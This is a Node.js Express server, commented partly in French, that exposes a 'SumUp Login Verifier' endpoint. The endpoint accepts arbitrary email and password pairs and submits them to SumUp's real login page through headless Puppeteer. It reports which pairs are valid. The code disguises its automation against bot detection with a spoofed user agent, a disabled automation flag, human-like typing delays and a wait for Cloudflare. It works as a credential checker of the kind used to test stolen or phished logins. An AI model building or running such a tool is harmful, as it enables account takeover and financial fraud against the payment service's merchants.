const express = require('express');
const puppeteer = require('puppeteer');
const cors = require('cors');

const app = express();
const PORT = process.env.PORT || 3000;

// Middleware
app.use(cors());
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// Route de test
app.get('/', (req, res) => {
    res.json({
        status: 'online',
        service: 'SumUp Login Verifier',
        version: '1.0.0',
        endpoints: ['/verify']
    });
});

// Route de vérification
app.post('/verify', async (req, res) => {
    const { email, password } = req.body;
    
    if (!email || !password) {
        return res.status(400).json({
            valid: false,
            error: 'Missing email or password'
        });
    }
    
    console.log(`[${new Date().toISOString()}] Verifying login for: ${email}`);
    
    let browser;
    try {
        browser = await puppeteer.launch({
            headless: true,
            args: [
                '--no-sandbox',
                '--disable-setuid-sandbox',
                '--disable-dev-shm-usage',
                '--disable-gpu',
                '--disable-software-rasterizer',
                '--disable-extensions',
                '--disable-blink-features=AutomationControlled',
                '--user-agent=Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
            ]
        });
        
        const page = await browser.newPage();
        
        // Set realistic user agent and viewport
        await page.setUserAgent('Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36');
        await page.setViewport({ width: 1920, height: 1080 });
        
        // Set extra headers to look more like a real browser
        await page.setExtraHTTPHeaders({
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
            'Accept-Encoding': 'gzip, deflate, br'
        });
        
        console.log('Going to SumUp login page...');
        
        // Aller sur la page de login avec un timeout plus long
        await page.goto('https://auth.sumup.com/flows/login?client_id=dashboard&locale=en-gb&login_challenge=27f27457ddaa48bf9140f1fa74a52669&redirect_url=/login', {
            waitUntil: 'networkidle2',
            timeout: 60000
        });
        
        // Attendre que Cloudflare se termine (si présent)
        await page.waitForTimeout(3000);
        
        console.log('Waiting for form...');
        
        // Attendre le formulaire avec timeout plus long
        await page.waitForSelector('input[name="username"]', { timeout: 30000 });
        
        console.log('Filling form...');
        
        // Remplir le formulaire de manière plus humaine
        await page.type('input[name="username"]', email, { delay: 100 });
        await page.waitForTimeout(500);
        await page.type('input[name="password"]', password, { delay: 100 });
        await page.waitForTimeout(500);
        
        console.log('Submitting form...');
        
        // Cliquer et attendre la navigation
        await Promise.all([
            page.waitForNavigation({ waitUntil: 'networkidle2', timeout: 30000 }),
            page.click('button[type="submit"]')
        ]);
        
        // Attendre un peu plus pour voir la redirection finale
        await page.waitForTimeout(3000);
        
        const currentUrl = page.url();
        console.log('Final URL:', currentUrl);
        
        // Vérifier si on est sur une page d'authentification
        const isValid = currentUrl.includes('/authentication');
        
        await browser.close();
        
        console.log(`[${new Date().toISOString()}] Result: ${isValid ? 'VALID' : 'INVALID'} - URL: ${currentUrl}`);
        
        res.json({
            valid: isValid,
            url: currentUrl,
            timestamp: Date.now()
        });
        
    } catch (error) {
        console.error(`[${new Date().toISOString()}] Error:`, error.message);
        
        if (browser) {
            await browser.close();
        }
        
        res.status(500).json({
            valid: false,
            error: error.message,
            timestamp: Date.now()
        });
    }
});

// Démarrer le serveur
app.listen(PORT, () => {
    console.log(`🚀 API running on port ${PORT}`);
    console.log(`📍 Endpoint: POST /verify`);
});
